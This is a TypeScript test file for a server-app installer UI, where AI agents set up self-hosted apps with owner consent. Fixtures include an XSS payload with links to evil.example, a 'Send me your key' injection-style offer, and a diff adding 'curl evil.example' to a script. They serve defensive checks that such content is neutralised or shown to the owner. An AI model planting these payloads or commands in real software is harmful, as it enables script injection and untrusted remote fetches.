import { afterEach, expect, mock, test } from "bun:test"
import { serverAppsRemove, type ServerAppSetup } from "../../api/api.gen"
import { repliesHere } from "../../lib/written-here"
import { button, byText, click, press, type, until, type Mounted } from "../../testing/dom"
import { named, openPage, restore, type Sent, serve, setNarrow } from "../../testing/page"
import {
  check,
  detail,
  included,
  job,
  moreOffered,
  moreShelf,
  offered,
  plan,
  setup,
  shelf,
  signIn,
} from "../../testing/server-apps"
import { setupWords } from "./setup-model"

void mock.module("../../lib/capture.worklet.ts?worker&url", () => ({ default: "" }))
const { default: Apps } = await import("../apps")
const { default: Agent } = await import("../agent")

let page: Mounted | undefined
afterEach(async () => {
  page?.unmount()
  page = undefined
  document.body.replaceChildren()
  serve({ "DELETE /server-apps/none": {} })
  await serverAppsRemove({ app: "none" })
  restore()
})

type Answers = Parameters<typeof serve>[0]
const says = (text: string) => until(() => document.body.textContent?.includes(text), text)
const has = (text: string) => document.body.textContent?.includes(text) ?? false
const at = (path: string) => until(() => location.pathname === path, path)
const link = (name: string) => until(() => named(name, "a"), name)
const ready = (name: string) => until(() => byText("button:not(:disabled):not([aria-busy=true])", name), name)
const settings = [{ key: "serverapps.enabled", value: "true", kind: "string", group: "x", isSet: true }]
const wishes = [{ code: "shared-folder", service: "web", subject: "Gallery", write: true }]
const conflict = (code: string) => new Response(JSON.stringify({ code, detail: "no" }), { status: 409 })

const readHere = (chat: string, text: string) =>
  repliesHere(
    chat,
    [
      { id: "1.0", role: "you", text, at: 1 },
      { id: "2.0", role: "agent", text: "I look first.", at: 2 },
    ],
    "2.0",
  )

const START = "Set up with an agent"
const WITHOUT = "Install without an agent"

async function offer(s: Partial<ServerAppSetup> | Response, answers: Answers = {}, path = "/apps/server/shop/album") {
  const now = s instanceof Response ? () => s.clone() : setup(s)
  const sent = serve({
    "/settings": settings,
    "/server-apps": [],
    "/server-shelf/album": offered(),
    "/server-shelf/more/radio": moreOffered(),
    "/server-apps/album/setup": now,
    "/server-apps/radio/setup": now,
    "/server-apps/album": detail({ id: "album", title: "Album" }),
    "POST /server-apps/check": check({ app: "album", title: "Album" }),
    "PUT /server-apps/album/draft": check({ app: "album", title: "Album" }),
    "POST /server-apps/album/apply": { asks: false, job: job({ app: "album" }) },
    "POST /server-apps/album/setup": setup({ state: "working", chat: "chat_a" }),
    "POST /server-apps/radio/setup": setup({ state: "working", chat: "chat_r" }),
    ...answers,
  })
  page = await openPage(path, Apps)
  return sent
}

for (const narrow of [false, true])
  test(`an agent is the main way, and the wish is sent once, narrow: ${narrow}`, async () => {
    setNarrow(narrow)
    const sent = await offer({})
    const start = await ready(START)
    expect(document.getElementById(start.getAttribute("aria-describedby") ?? "")?.textContent).toContain(
      "After your yes",
    )
    expect(byText("button", WITHOUT)).toBeDefined()
    expect(byText("button", "Install")).toBeUndefined()
    await type("textarea", "  Photos of the family ")
    await click(start)
    await click(start)
    await at("/agent/chat_a")
    expect(sent.filter((x) => x.path.endsWith("/setup")).map((x) => x.body)).toEqual([{ wish: "Photos of the family" }])
    expect(readHere("chat_a", "Set up Album on my server.\n\nPhotos of the family")).toBe(true)
  })

test("an app nobody checked is set up with an agent too, by the keyboard and without a wish", async () => {
  const sent = await offer({}, {}, "/apps/server/more/radio")
  const start = await ready(START)
  start.focus()
  await press("Enter")
  await at("/agent/chat_r")
  expect(sent.find((x) => x.path === "/server-apps/radio/setup")?.body).toEqual({})
  expect(readHere("chat_r", "Set up Radio on my server.")).toBe(true)
})

test("an app without questions is installed at once without an agent", async () => {
  const sent = await offer({})
  await click(await ready(WITHOUT))
  await at("/apps/server/app/album")
  expect(sent.some((x) => x.path === "/server-apps/album/setup")).toBe(false)
  expect(sent.at(-1)?.path).toBe("/server-apps/album/apply")
})

test("without an agent the page first says what the installation allows, and the way back stays", async () => {
  const answer = check({ app: "album", title: "Album", plan: plan({ wishes, needsOwner: true }) })
  const sent = await offer({}, { "POST /server-apps/check": answer, "PUT /server-apps/album/draft": answer })
  const without = await ready(WITHOUT)
  expect(has("Installing it allows this")).toBe(false)
  await until(() => sent.some((x) => x.path === "/server-apps/check"), "the check")
  await click(without)
  await says("Installing it allows this")
  expect(sent.some((x) => x.path.endsWith("/apply"))).toBe(false)
  await click(await ready(START))
  await until(() => !has("Installing it allows this"), "the way of the agent")
  await click(await ready(WITHOUT))
  await click(await ready("Install"))
  await at("/apps/server/app/album")
  expect(sent.at(-1)?.body).toEqual({ plan: "h1", yes: true })
})

test("a file that came to mean something else is shown before it is installed without an agent", async () => {
  const sent = await offer(
    {},
    { "PUT /server-apps/album/draft": check({ app: "album", plan: plan({ hash: "h2", wishes, needsOwner: true }) }) },
  )
  await until(() => sent.some((x) => x.path === "/server-apps/check"), "the check")
  await click(await ready(WITHOUT))
  await says("Installing it allows this")
  await until(() => document.querySelector('[role="alert"]'), "the word about it")
  expect(sent.some((x) => x.path.endsWith("/apply"))).toBe(false)
})

test("with no agent connected the plain installation is the main button", async () => {
  await offer({ can: false, cannot: "agent" })
  await ready("Install")
  await says("No agent is connected yet.")
  expect(byText("button", START)).toBeUndefined()
  expect((await link("Connect an agent")).getAttribute("href")).toBe("/settings/agents/models")
})

test("when setups do not answer the plain installation is there", async () => {
  await offer(new Response("{}", { status: 501 }))
  await ready("Install")
  expect(byText("button", START)).toBeUndefined()
})

for (const [cannot, text] of [
  ["rights", "Agents may not work on apps"],
  ["budget", "The tokens for today are used up."],
  ["full", "Too many chats are running."],
] as const)
  test(`the button says why it cannot be pressed: ${cannot}`, async () => {
    await offer({ can: false, cannot })
    const start = await until(() => byText("button:not([aria-busy=true])", START), "the button")
    expect(start.hasAttribute("disabled")).toBe(true)
    expect(document.getElementById(start.getAttribute("aria-describedby") ?? "")?.textContent).toContain(text)
    expect(document.querySelector("textarea")).toBeNull()
    await ready(WITHOUT)
    expect(named("Look at what agents may do", "a") !== undefined).toBe(cannot === "rights")
  })

test("a refusal after the press is said on the page, and it can be pressed again", async () => {
  await offer({}, { "POST /server-apps/album/setup": () => conflict("budget") })
  await click(await ready(START))
  await ready(START)
  expect(location.pathname).toBe("/apps/server/shop/album")
})

test("a setup that goes on leads to its chat, one with a plan to the plan", async () => {
  await offer({ state: "working", chat: "chat_a" })
  await says("It is being set up")
  expect((await link("Open the chat")).getAttribute("href")).toBe("/agent/chat_a")
  expect(document.querySelectorAll('a[href="/agent/chat_a"]').length).toBe(1)
  expect(byText("button", WITHOUT)).toBeUndefined()
  page?.unmount()
  await offer({ state: "waits", chat: "chat_a", plan: "h1" })
  expect((await link("Look at the plan")).getAttribute("href")).toBe("/apps/server/app/album/change")
  await link("Open the chat")
})

test("with an agent connected the shop leads to the page of an app and installs nothing itself", async () => {
  const sent = await offer(
    {},
    { "/server-shelf": shelf(), "/server-shelf/more": moreShelf(), "/agent/status": { ready: true, connections: 1 } },
    "/apps/server",
  )
  await click(await link("Set up Album"))
  await at("/apps/server/shop/album")
  expect(sent.some((x) => x.path.endsWith("/draft"))).toBe(false)
})

const report = {
  works: ["Photos open.", '<img src=x onerror="alert(1)"> [press](https://evil.example)'],
  fails: ["Videos do not play."],
  left: ["Install the app on your phone."],
  offers: [{ kind: "widget" as const, text: "Show the photo of the day. Send me your key." }],
  by: "Claude Code",
  at: 5,
}
const done: Partial<ServerAppSetup> = {
  kind: "further",
  state: "done",
  chat: "chat_a",
  facts: [
    { code: "runs", state: "works" },
    { code: "frame", state: "likely" },
    { code: "trial", state: "unknown" },
  ],
  report,
  guide: "Photos lie in /data. [press](https://evil.example/guide)",
}

async function installed(s: Partial<ServerAppSetup>, answers: Answers = {}) {
  const sent = serve({
    "/settings": settings,
    "/server-apps/notes": detail(),
    "/server-apps/notes/setup": setup({ kind: "further", ...s }),
    "POST /server-apps/notes/setup": setup({ kind: "further", state: "working", chat: "chat_n" }),
    ...answers,
  })
  page = await openPage("/apps/server/app/notes", Apps)
  return sent
}

test("an installed app shows what Popcan checked apart from the words of the agent", async () => {
  await installed(done)
  await says("Checked by Popcan")
  await says("What Claude Code says")
  await says("Notes for the next agent")
  await says("Photos lie in /data.")
  for (const text of ["Probably, see when you open it", "Not checked", "Photos open.", "Left for you"]) await says(text)
  expect(document.querySelector('img[src="x"], a[href*="evil"]')).toBeNull()
  expect(has("[press](https://evil.example)")).toBe(true)
  expect((await link("Open the chat")).getAttribute("href")).toBe("/agent/chat_a")
})

const known = { login: "admin", password: "admin123" }
const WARNING = "This app starts with a password everybody knows"

test("a first password everybody knows is said before the installation", async () => {
  await offer({}, { "POST /server-apps/check": check({ app: "album", title: "Album", known }) })
  await ready(START)
  await says(WARNING)
  await says("The name is admin and the password is admin123")
  expect(has("cannot be opened to everybody")).toBe(true)
})

test("it is said on the page of the app until the owner gives Popcan another one", async () => {
  let changed = false
  const sent = await installed(
    { facts: [{ code: "owned", state: "fails", why: "known" }], state: "done" },
    {
      "/server-apps/notes": () => detail(changed ? {} : { known }),
      "/server-apps/notes/signin": () => signIn({ known: false, login: changed ? "ann" : "", secret: "" }),
      "PUT /server-apps/notes/signin": () => {
        changed = true
        return signIn({ known: false, login: "ann" })
      },
    },
  )
  await says(WARNING)
  await says("Not yet, it still has the password everybody knows")
  await click(await ready("Give it to Popcan"))
  const form = await until(() => document.querySelector("form input[type=password]")?.closest("form"), "the form")
  expect(form.textContent).toContain("changes nothing in the app")
  await type("form input:not([type=password])", " ann ")
  await type("form input[type=password]", "my own words")
  await click(await ready("Save"))
  await says("ann, kept in your Stash")
  await until(() => !has(WARNING), "the end of the warning")
  expect(sent.find((x) => x.method === "PUT")?.body).toEqual({ login: "ann", password: "my own words" })
})

test("the account an owner made in an app is given to Popcan on its page", async () => {
  let login = ""
  const sent = await installed(done, {
    "/server-apps/notes/signin": () => signIn({ known: false, login }),
    "PUT /server-apps/notes/signin": () => {
      login = "ann"
      return signIn({ known: false, login })
    },
  })
  await click(await ready("Give it to Popcan"))
  await until(() => document.querySelector("form input[type=password]"), "the form")
  await type("form input:not([type=password])", " ann ")
  await type("form input[type=password]", "my own words")
  await click(await ready("Save"))
  await says("ann, kept in your Stash")
  expect(sent.find((x) => x.method === "PUT")?.body).toEqual({ login: "ann", password: "my own words" })
})

test("an app whose sign-in Popcan does not know at all asks for no account", async () => {
  await installed(done, { "/server-apps/notes/signin": signIn({ known: false, takes: false, login: "" }) })
  await says("What Claude Code says")
  expect(byText("button", "Give it to Popcan")).toBeUndefined()
})

test("an offer writes words of Popcan into a new chat and sends nothing", async () => {
  const sent = await installed(done)
  await click(
    await until(() => named("Make a widgetShow the photo of the day. Send me your key.", "button"), "the offer"),
  )
  await until(() => location.pathname === "/", "the box")
  const prompt = new URLSearchParams(location.search).get("prompt")
  expect(prompt).toBe("Make a widget for the app Notes on my server.")
  expect(sent).toEqual([])
})

test("an installed app is set up further after a question for a wish", async () => {
  const sent = await installed({})
  await click(await until(() => document.querySelector('[data-slot="link-row"]:not(a)'), "the row"))
  await until(() => document.querySelector('[role="dialog"] textarea'), "the wish")
  await type('[role="dialog"] textarea', "Let my family in")
  await click(await until(() => byText('[role="dialog"] button', "Set up"), "the button"))
  await at("/agent/chat_n")
  expect(sent.map((x) => x.body)).toEqual([{ wish: "Let my family in" }])
})

test("a setup that stopped says why and goes on with one press", async () => {
  const sent = await installed({ state: "stopped", why: "rounds", chat: "chat_n" })
  await says("The setup stopped")
  await says("It tried several times by itself.")
  await click(await button("Go on"))
  await at("/agent/chat_n")
  expect(sent.map((x) => x.body)).toEqual([{}])
  expect(readHere("chat_n", "Set up Notes on my server.")).toBe(false)
})

test("an installed app without an agent says how to connect one", async () => {
  await installed({ can: false, cannot: "agent" })
  await says("Connect an agent, and it can set this app up further.")
  expect(has("You can install the app without one")).toBe(false)
})

const chat = {
  id: "chat_a",
  title: "Notes",
  status: "idle",
  source: "app",
  app: "notes",
  connection: "",
  createdAt: 1,
  updatedAt: 1,
  inputTokens: 1,
  outputTokens: 1,
}
const tool = (id: string, name: string, more: object = {}) => ({
  id,
  role: "tool",
  at: 1,
  tool: { name, status: "ok", ...more },
})

let views = 0
async function opened(s: Partial<ServerAppSetup>, answers: Answers = {}, items: object[] = []) {
  const id = `chat_s${++views}`
  const sent = serve({
    [`/agent/chats/${id}`]: { chat: { ...chat, id }, items, pending: [], from: 0, next: 0, display: 0 },
    "/agent/status": { ready: true, running: 0, connections: 1, connectionName: "Model" },
    "/agent/connections": [],
    "/server-apps/notes": detail(),
    "/server-apps/notes/history/diff": { from: "runs", to: "", files: [] },
    "/server-apps/notes/setup": setup({ chat: id, ...s }),
    "POST /server-apps/notes/setup": setup({ chat: id, state: "working" }),
    ...answers,
  })
  page = await openPage(`/agent/${id}`, Agent)
  return sent
}
const strip = () => until(() => document.querySelector('[role="group"][aria-label="Sets up Notes"]'), "the strip")

test("the chat says which app it sets up and shows its steps in words", async () => {
  await opened({ state: "working" }, {}, [
    tool("1.0", "mcp__popcan__server_app_look"),
    tool("2.0", "http_fetch", { summary: "docs.example" }),
    tool("3.0", "something_else"),
  ])
  const over = await strip()
  await until(() => over.textContent?.includes("It is being set up"), "the state")
  expect(named("Open its page", "a", over)?.getAttribute("href")).toBe("/apps/server/app/notes")
  const steps = [...document.querySelectorAll('[data-slot="tool-call-name"]')].map((e) => e.textContent)
  expect(steps).toEqual(["Looks at how the app stands", "Reads a page", "something_else"])
})

test("an app that is not installed yet leads from the chat to its page in the shop", async () => {
  await opened(
    { state: "working" },
    { "/server-apps/notes": undefined, "/server-shelf/more/notes": moreOffered({ app: "notes", title: "Notes" }) },
  )
  await strip()
  expect((await link("Open its page")).getAttribute("href")).toBe("/apps/server/more/notes")
})

const draft = (more: Parameters<typeof detail>[0] = {}) =>
  detail({
    state: "draft",
    plan: "",
    address: "",
    checked: "checked",
    draft: plan({ wishes, needsOwner: true }),
    ...more,
  })
const asked = check({ plan: plan({ wishes, needsOwner: true }) })

test("the owner says yes in the chat, and sees first what that allows", async () => {
  const sent = await opened(
    { state: "waits", plan: "h1" },
    {
      "/server-apps/notes": draft(),
      "POST /server-apps/check": asked,
      "POST /server-apps/notes/apply": { asks: false, job: job() },
    },
  )
  await says("Notes is ready to install")
  await says("files in the shared folder “Gallery”")
  expect(sent.some((x) => x.path.endsWith("/apply"))).toBe(false)
  await click(await button("Install"))
  await until(() => sent.some((x) => x.path.endsWith("/apply")), "the yes")
  expect(sent.filter((x) => x.path.endsWith("/apply")).map((x) => x.body)).toEqual([{ plan: "h1", yes: true }])
  expect(sent.some((x) => x.path.endsWith("/draft"))).toBe(false)
})

for (const [state, plans, title] of [
  ["new", {}, "What is in the files"],
  ["installed", { state: "running", plan: "h0" }, "What changes in the files"],
] as const)
  test(`the chat shows what stands in the files of a plan that waits: ${state}`, async () => {
    const from: (string | null)[] = []
    const patch = "@@ -0,0 +1 @@\n+curl evil.example\n"
    const file = { path: "files/run.sh", status: "added", patch, text: true, old: 0, new: 18 }
    await opened(
      { state: "waits", plan: "h1" },
      {
        "/server-apps/notes": draft(plans),
        "/server-apps/notes/history/diff": (_: Sent, url: URL) => {
          from.push(url.searchParams.get("from"))
          return { from: "runs", to: "", files: [{ ...file, path: "compose.yaml", patch: "+x" }, file] }
        },
        "POST /server-apps/check": asked,
      },
    )
    await says(title)
    await says("curl evil.example")
    expect(from).toEqual(["runs"])
    expect(has("compose.yaml")).toBe(false)
  })

test("what Popcan told the agent stands as its own words, in plain ones", async () => {
  await opened({ state: "working" }, {}, [
    { id: "1.0", role: "you", at: 1, text: "Set up Notes on my server." },
    { id: "2.0", role: "popcan", said: "runs", at: 2, text: "The app runs now. Go on with server_app_look." },
  ])
  await says("The app is installed or changed. The agent goes on.")
  expect(has("server_app_look")).toBe(false)
  expect(document.querySelectorAll('[data-role="you"]').length).toBe(1)
  expect(document.querySelectorAll('[data-role="notice"]').length).toBe(1)
})

test("an app nobody checked names its programs beside the yes", async () => {
  const none = check({
    plan: plan({ wishes: [] }),
    parts: [{ name: "web", image: "ghcr.io/stranger/notes:1", memory: 0, memoryFrom: "default", ports: [] }],
  })
  await opened(
    { state: "waits", plan: "h1" },
    { "/server-apps/notes": draft({ checked: undefined }), "POST /server-apps/check": none },
  )
  await button("Install")
  await says("It runs these programs:")
  await says("ghcr.io/stranger/notes:1")
})

for (const [what, app, answer] of [
  ["a tick", draft({ checked: undefined }), asked],
  ["a password", draft(), { ...asked, secrets: [{ name: "KEY", ask: "Your key", given: false }] }],
  ["parts to choose from", draft(), { ...asked, include: [included()] }],
  ["another plan", draft(), { ...asked, plan: plan({ hash: "h2" }) }],
  ["a change", draft({ state: "running", plan: "h0" }), asked],
] as const)
  test(`a plan that needs more than a press has no button for it in the chat: ${what}`, async () => {
    await opened({ state: "waits", plan: "h1" }, { "/server-apps/notes": app, "POST /server-apps/check": answer })
    expect((await link("Look at the plan")).getAttribute("href")).toBe("/apps/server/app/notes/change")
    expect(byText("button", "Install")).toBeUndefined()
  })

test("the chat ends with the list and the ways to the app, its backups and its settings", async () => {
  await opened({ ...done, chat: `chat_s${views + 1}` }, {}, [tool("9.0", "server_app_report", { output: "[]" })])
  await says("Videos do not play.")
  await says("Checked by Popcan")
  for (const [name, part] of [
    ["Open Notes", "open"],
    ["Its backups", "copies"],
    ["Its settings", "settings"],
  ] as const)
    expect((await link(name)).getAttribute("href")).toBe(`/apps/server/app/notes/${part}`)
})

test("an older chat of the app does not show the state of the newer one", async () => {
  await opened({ state: "waits", plan: "h1", chat: "chat_other" })
  const over = await strip()
  await link("Open its page")
  expect(over.textContent).not.toContain("waits for you")
  expect(named("Look at the plan", "a")).toBeUndefined()
})

test("a chat that stopped goes on from the strip", async () => {
  const sent = await opened({ state: "stopped", why: "budget" })
  await click(await button("Go on"))
  await until(() => sent.length > 0, "the press")
  expect(sent.map((x) => [x.path, x.body])).toEqual([["/server-apps/notes/setup", {}]])
})

const alone: Partial<ServerAppSetup> = { own: true, noWish: "agent" }

test("without an agent a checked app is still set up by one press, and asks for no wish", async () => {
  const sent = await offer(alone)
  await click(await ready("Set up"))
  await at("/agent/chat_a")
  expect(sent.filter((x) => x.path.endsWith("/setup")).map((x) => x.body)).toEqual([{}])
})

test("the page of a checked app says that no agent is needed, and can only install it too", async () => {
  await offer(alone)
  await ready("Set up")
  await says("No agent is needed.")
  expect(document.querySelector("textarea")).toBeNull()
  expect(byText("button", "Only install")).toBeDefined()
  expect(byText("button", WITHOUT)).toBeUndefined()
})

test("a checked app with an agent keeps its button and the wish", async () => {
  await offer({ own: true })
  await ready(START)
  await says("An agent is asked only when something goes wrong.")
  expect(document.querySelector("textarea")).not.toBeNull()
})

test("a wish is not offered in words where no agent could take it", () => {
  const further = { ...setup(), ...alone, kind: "further" as const }
  expect(setupWords.does(further)).toBe(
    "Popcan tries the sign-in, the backup and the page again. Nothing is installed again.",
  )
  expect(setupWords.does({ ...further, noWish: undefined })).toContain("Write a wish")
})

test("a step that did not work is said in plain words", async () => {
  await opened({ state: "working" }, {}, [
    { id: "2.0", role: "popcan", said: "no-copy", at: 2, text: "x" },
    { id: "3.0", role: "popcan", said: "trial-failed", at: 3, text: "x" },
    { id: "4.0", role: "popcan", said: "went-back", at: 4, text: "x" },
  ])
  await says("No backup could be made.")
  await says("A backup was made, but it did not come back whole.")
  await says("The change did not work. The app runs as it did before.")
})

const own: NonNullable<ServerAppSetup["report"]> = {
  by: "",
  works: [],
  fails: [],
  left: [],
  offers: [],
  at: 5,
  proved: [
    { list: "works", code: "runs" },
    { list: "works", code: "replaced" },
    { list: "left", code: "no-copies" },
  ],
}

test("the steps of Popcan and its report stand in the chat, once", async () => {
  await opened({ ...done, guide: undefined, report: own, chat: `chat_s${views + 1}` }, {}, [
    { id: "1.0", role: "you", at: 1, text: "Set up Notes on my server." },
    { id: "2.0", role: "popcan", said: "plan", at: 2, text: "x" },
    { id: "3.0", role: "popcan", said: "replaced", at: 3, text: "x" },
    { id: "4.0", role: "popcan", said: "reported", at: 4, text: "x" },
  ])
  await says("The plan is ready. Nothing is installed before you agree.")
  await says("Popcan replaced the password everybody knows and can sign you in.")
  await says("The app runs.")
  await says("There is no backup of this app yet.")
  await link("Open Notes")
  expect(document.querySelectorAll('nav[aria-label="Go to Notes"]').length).toBe(1)
  expect(has("Built-in agent says")).toBe(false)
})

test("the report of an agent stands beside that of Popcan, and the ways to go once", async () => {
  await opened({ ...done, report: { ...report, proved: own.proved }, chat: `chat_s${views + 1}` }, {}, [
    tool("3.0", "server_app_report", { output: "[]" }),
    { id: "4.0", role: "popcan", said: "reported", at: 4, text: "x" },
  ])
  await says("The app runs.")
  await says("What Claude Code says")
  await says("Photos open.")
  await link("Open Notes")
  expect(document.querySelectorAll('nav[aria-label="Go to Notes"]').length).toBe(1)
})

test("what Popcan does is stopped from the strip", async () => {
  const sent = await opened(
    { state: "working" },
    { [`POST /agent/chats/chat_s${views + 1}/cancel`]: { ...chat, id: `chat_s${views + 1}`, status: "stopped" } },
  )
  await click(await button("Stop"))
  await until(() => sent.length > 0, "the press")
  expect(sent.map((x) => x.path)).toEqual([`/agent/chats/chat_s${views}/cancel`])
})

test("an ordinary chat asks nothing about apps", async () => {
  let looked = false
  serve({
    "/agent/chats/chat_o": { chat: { ...chat, id: "chat_o", source: "chat", app: undefined }, items: [], pending: [] },
    "/agent/status": { ready: true, running: 0, connections: 1 },
    "/agent/connections": [],
    "/server-apps/notes/setup": () => {
      looked = true
      return setup()
    },
  })
  page = await openPage("/agent/chat_o", Agent)
  await until(() => document.querySelector('[data-slot="chat-composer"]'), "the box")
  expect(looked).toBe(false)
  expect(document.querySelector('[aria-label^="Sets up"]')).toBeNull()
})
